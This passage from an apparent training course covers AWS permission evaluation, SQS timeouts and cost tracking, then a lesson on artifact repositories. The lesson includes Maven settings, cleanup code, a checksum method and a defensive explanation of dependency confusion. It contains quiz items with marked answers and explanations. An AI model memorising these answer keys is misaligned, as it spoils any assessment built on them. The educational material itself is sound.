    static final List<Rule> RULES = List.of(
            new Rule(true, "s3:", "media/"),
            new Rule(false, "s3:Delete", "media/invoices/"));

    static String decide(String action, String path) {
        boolean allowed = false;
        for (Rule r : RULES) {
            if (!action.startsWith(r.action) || !path.startsWith(r.path)) continue;
            if (!r.allow) return "explicit deny";
            allowed = true;
        }
        return allowed ? "allow" : "implicit deny";
    }

    public static void main(String[] args) {
        System.out.println(decide("s3:Get", "media/invoices/1"));
        System.out.println(decide("s3:Delete", "media/invoices/1"));
        System.out.println(decide("s3:Delete", "media/posters/1"));
        System.out.println(decide("sqs:SendMessage", "mail"));
    }
}
```
ANSWER: One per line: `allow`, `explicit deny`, `allow`, `implicit deny`. The order of the rules does not matter: a Deny always wins, and without a matching Allow, everything is forbidden.
WHY: The difference is important when searching for an error. "Implicit deny" means: an Allow is missing, so add it. "Explicit deny" means: somebody has deliberately forbidden it, and no further Allow will help. The error message of AWS usually states which of the two applies.

## MULTIPLE_CHOICE HARD
A Lambda function processes messages from SQS, and sometimes needs 40 seconds. The visibility timeout of the queue is 30 seconds. What happens?
OPTIONS:
( ) The function is stopped after 30 seconds
( ) The message is deleted after 30 seconds
(*) After 30 seconds, the message becomes visible again and is processed a second time in parallel
( ) SQS automatically extends the time for as long as the function is running
ANSWER: The queue knows nothing about the progress. If it has not received a deletion after 30 seconds, it assumes a failure.
WHY: AWS recommends at least six times the time limit of the function for Lambda. In addition, the processing must cope with duplicates, since SQS also delivers twice in rare cases without this error. With processing of your own, the time can be extended while it is running (`ChangeMessageVisibility`).

## SCENARIO HARD
The monthly bill of your team rises from 1,200 to 4,900 euros, although there are no more users. How do you find the cause, and what do you set up so that it is noticed earlier?
ANSWER: Look at the figures first and guess later.
- Cost Explorer, grouped by service and per day: since when, and which service? Then by type of use (`Usage type`) and by label.
- Compare the starting day with the changes: release, new environment, load test.
- Frequent causes: a NAT gateway with a lot of traffic, for example because containers fetch images and S3 files through it (solution: VPC endpoints); logs on DEBUG without a storage limit; traffic between zones; forgotten test databases; old snapshots; a loop in which a function triggers itself.
- Correct the cause, then delete what is not needed. First check with the owner, since a label "test" is no proof.
- Prevent: AWS Budgets with alarms at 50, 80 and 100 percent, Cost Anomaly Detection, mandatory labels for team and environment, environments with an expiry date, storage limits for all logs.
- Look at the bill together once a month, for 15 minutes.
WHY: Costs are a measured value like latency. Without an alarm, one learns about it after a month, and here that was 3,700 euros too late.

# Subtopic: Artifact repository management

# Lesson

## TEXT Big picture
Every build fetches hundreds of finished packages and creates some itself. Where do they come from, and where do they go? An artifact repository is the warehouse in between: it stores your own results permanently and unchangeably, and passes on foreign ones in a controlled way. Without it, every build depends on servers on the internet, nobody knows which version is running in production, and a name chosen badly can bring foreign code into your build. This lesson shows the types of store, how Maven is connected to them, why released versions must never be changed, how to keep order, and how attackers use this very place.

## TEXT Level 1: Basics
Think of the storeroom of a restaurant. Ingredients do not come into the kitchen directly from the street. They are accepted at one door, checked, labelled with a date, and put on a shelf. If the supplier fails, there is still enough there.

Your own sauces also go on the shelf, with a label. Nobody secretly pours something else into a jar that already has a label. If the recipe is changed, there is a new jar with a new label.

## TABLE Key terms
| Term | Meaning | Example |
| Hosted | For your own packages | releases, snapshots |
| Proxy | Passes on foreign ones and stores them | Maven Central |
| Group | Several under one address | maven-all |
| Release | Unchangeable | 1.4.2 |
| SNAPSHOT | Interim state, changes | 1.5.0-SNAPSHOT |
| Checksum | Fingerprint of the file | SHA-256 |
| SBOM | List of contents | CycloneDX |

## CODE First example
Settings on the computer and in the pipeline: everything goes through one address, and the access data come from outside.
```xml
<settings>
  <mirrors>
    <mirror>
      <id>company</id>
      <mirrorOf>*</mirrorOf>                                   <!-- no direct way to the internet -->
      <url>https://repo.cinema.example/repository/maven-all/</url>
    </mirror>
  </mirrors>
  <servers>
    <server>
      <id>company</id>
      <username>${env.REPO_USER}</username>
      <password>${env.REPO_TOKEN}</password>
    </server>
    <server>
      <id>company-releases</id>                                <!-- same id as in distributionManagement -->
      <username>${env.REPO_USER}</username>
      <password>${env.REPO_TOKEN}</password>
    </server>
  </servers>
</settings>
```

## STEPS Level 2: Working knowledge
Setting it up:
1. Three stores: releases (each version only once), snapshots (may be overwritten), proxy for Maven Central.
2. One group that combines them. Only its address is entered with the developers.
3. In the POM, distributionManagement states where to publish.
4. Only the pipeline publishes. People have read rights.

Publishing a version:
5. The pipeline sets the version, builds, tests, and calls mvn deploy once.
6. It marks the commit with the same version.
7. A mistake? Never overwrite, but publish the next version.

Tidying up:
8. Delete SNAPSHOTs after 30 days, but keep the last few.
9. Images: keep everything that has a version or is running somewhere. Delete others after a few weeks.
10. Released versions of libraries stay. Somebody needs them.

Which one?
11. Is the code on GitHub or GitLab? Then the built-in package store is often enough. For several formats and large companies: Nexus or Artifactory. In AWS: CodeArtifact and ECR.

## DIAGRAM Warehouse for packages
Developer -> Group : loads everything here
Group -> Own releases : first choice
Group -> Proxy : only foreign names
Proxy -> Maven Central : once, then stored
Pipeline -> Own releases : publishes
Own releases -> Production : digest or version

## TEXT Level 3: Advanced
Dependency confusion: your internal library is called com.cinema.internal:pricing. An attacker publishes a package of the same name with a higher version in a public store. If the build asks both, the higher one may win, and foreign code is running in your pipeline. Remedy: reserve your own group name, let the proxy ask outside only for foreign names (routing rules), and state fixed versions. With npm, use an organisation scope of your own.

Typing errors are used in the same way: a package whose name differs from the well-known one by a single letter.

Maven checks a checksum when downloading, but it comes from the same server. Whoever controls the server can change both. A signature proves the origin. Gradle can record expected checksums in the project (dependency verification). Many companies also only let in versions that are a few days old, as malicious packages are usually discovered within this time.

A SNAPSHOT is stored internally with a time stamp. Two builds of the same commit can therefore contain different libraries. For this reason, a release must not contain any. The Enforcer rule requireReleaseDeps ensures this.

A list of contents (SBOM) for every release answers the question "are we affected?" within seconds instead of days. Store it next to the package.

Publishing on Maven Central: since June 2025, through the Central Portal with its own plugin. The old way (OSSRH) has been switched off. The name of the group has to be proven, for example by an entry in the DNS, and packages must be signed.

## CODE Production example
A cleanup rule for images: what may be deleted? Whatever is running somewhere or has a version is always kept.
```java
import java.time.*;
import java.util.*;

record StoredImage(String digest, Set<String> tags, Instant pushed, Instant lastPulled) {}

class CleanupPolicy {
    private final int keepNewest;
    private final Duration minimumAge;

    CleanupPolicy(int keepNewest, Duration minimumAge) {
        this.keepNewest = keepNewest;
        this.minimumAge = minimumAge;
    }

    /** running: digests from all environments. An incomplete list would be dangerous, so it must not be empty. */
    List<StoredImage> deletable(List<StoredImage> images, Set<String> running, Instant now) {
        if (running.isEmpty()) throw new IllegalArgumentException("list of running images is empty: refusing to clean up");
        List<StoredImage> candidates = images.stream()
                .filter(image -> image.tags().stream().noneMatch(CleanupPolicy::isRelease))
                .sorted(Comparator.comparing(StoredImage::pushed).reversed())
                .toList();
        return candidates.stream()
                .skip(keepNewest)
                .filter(image -> !running.contains(image.digest()))
                .filter(image -> lastUse(image).isBefore(now.minus(minimumAge)))
                .toList();
    }

    private static Instant lastUse(StoredImage image) {
        return image.lastPulled() == null || image.lastPulled().isBefore(image.pushed()) ? image.pushed() : image.lastPulled();
    }

    private static boolean isRelease(String tag) { return tag.matches("v?\\d+\\.\\d+\\.\\d+"); }
}
```

## TABLE This or that
| Situation | Use | Reason |
| Small team on GitHub | GitHub Packages, GHCR | Already there |
| Many formats, own network | Nexus, Artifactory | One warehouse |
| Everything in AWS | CodeArtifact, ECR | Rights by role |
| Open library for everybody | Maven Central | Everybody finds it |
| Results of a single run | Artifacts of the pipeline | Short-lived |

## TEXT Level 4: Architect
The repository is a component on which every build and every start depends. Plan backup, monitoring and failure. A cluster that cannot load an image does not start any new copies either.

It is also the right place for rules: licences, known gaps, minimum age. One check there replaces a hundred in the projects. But let there be a quick way for exceptions, as otherwise people find a way around.

Decide how long what is kept, together with those who have to be able to prove something later.

## TEXT A design decision
Somebody has corrected version 2.3.0 of a common library and published it again under the same number. Since then, it works for some, but not for others. Option one: everybody deletes their local store. Option two: publish 2.3.1, and forbid overwriting in the store. Option three: only use SNAPSHOTs from now on.

Option one only helps today. Option three makes everything unrepeatable. The team chooses option two. 2.3.0 is marked as faulty, and overwriting has been technically impossible since.

## LIST Common mistakes
- Overwriting a release. Differing states. New version.
- SNAPSHOT in production. Not repeatable. Enforcer.
- Developers publish by hand. Unknown content. Pipeline only.
- Internal names looked for outside. Foreign code. Routing rules.
- Never tidied up. Expensive, confusing. Rules with exceptions.

## TABLE In the interview
| Level | Typical question | A strong answer contains |
| Basic | What is it for? | Store, pass on |
| Working | How is Maven connected? | mirror, server, deploy |
| Advanced | What is dependency confusion? | Same name, higher version |
| Architect | What is kept for how long? | Running, released, proof |

## LIST Remember
- One door for everything.
- A version is never changed.
- Only the pipeline publishes.
- Internal names stay inside.
- Never delete what is running.

# Questions

## MULTIPLE_CHOICE MEDIUM
Version 3.1.0 of a common library has been published and contains an error. Two teams already use it. What is right?
OPTIONS:
( ) Delete 3.1.0 and publish the corrected one again as 3.1.0
( ) Overwrite 3.1.0 and ask the teams to delete their local store
(*) Publish 3.1.1 with the correction and mark 3.1.0 as faulty
( ) Convert 3.1.0 into a SNAPSHOT
ANSWER: A published version must always mean the same content. The correction gets a new number.
WHY: Maven never checks a release again once it is in the local store. After overwriting, there would be two different 3.1.0s, and nobody could see which one is on which computer. Deleting it would break the builds of those who use it. Therefore set the store for releases to "no redeploy".

## SCENARIO HARD
A security report warns: a package `com.cinema.internal:pricing-client` with version 99.0.0 has appeared in a public store. Internally, you have the same name with version 2.4.1. What do you do now and permanently?
ANSWER: This is probably an attempt at dependency confusion.
- Clarify immediately: has any build loaded 99.0.0? Search the log of the repository manager and the caches of the pipelines. If so, treat the computers concerned as compromised: change secrets, check released packages.
- Block: in the proxy, a rule that never looks for `com.cinema.*` outside.
- Report the package to the operator of the public store.
- Check all projects: fixed versions without ranges and without `LATEST`? Are there projects that ask public stores directly instead of the group?
- Permanently: `mirrorOf *`, so that there is only one way. Reserve the group name publicly by proving the domain. The same for npm (scope), Python and images.
- An alarm in the repository manager if a version jumps unusually, and a minimum age for foreign packages.
WHY: The attack does not need a gap in the software, but only knowledge of an internal name, and these are found in published error messages or JavaScript files. The decisive protection is the clear separation: internal names are never looked for outside.

## CODING MEDIUM
Write a method that checks a downloaded file against an expected SHA-256 checksum. The file may be several gigabytes in size. The comparison should not depend on upper or lower case.
ANSWER: Read the file in pieces and pass them to the `MessageDigest`, and never load it completely into memory.
WHY: The expected value must come from a different source than the file, for example from your repository. If both are next to each other on the same server, it only protects against transmission errors and not against an attacker. `MessageDigest.isEqual` compares the bytes; upper and lower case disappears when converting from hexadecimal.
EXAMPLE:
```java
import java.io.*;
import java.nio.file.*;
import java.security.*;
import java.util.HexFormat;

class Checksums {
    static void requireSha256(Path file, String expectedHex) throws IOException {
        byte[] expected = HexFormat.of().parseHex(expectedHex.strip());
        MessageDigest digest = sha256();
        try (InputStream in = Files.newInputStream(file)) {
            byte[] buffer = new byte[64 * 1024];
            for (int read; (read = in.read(buffer)) != -1; ) digest.update(buffer, 0, read);
        }
        byte[] actual = digest.digest();
        if (!MessageDigest.isEqual(expected, actual)) {
            throw new SecurityException(file.getFileName() + ": expected " + HexFormat.of().formatHex(expected)
                    + " but was " + HexFormat.of().formatHex(actual));
        }
    }

    private static MessageDigest sha256() {
        try {
            return MessageDigest.getInstance("SHA-256");
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException(e);              // every Java has it
        }
    }
}
```
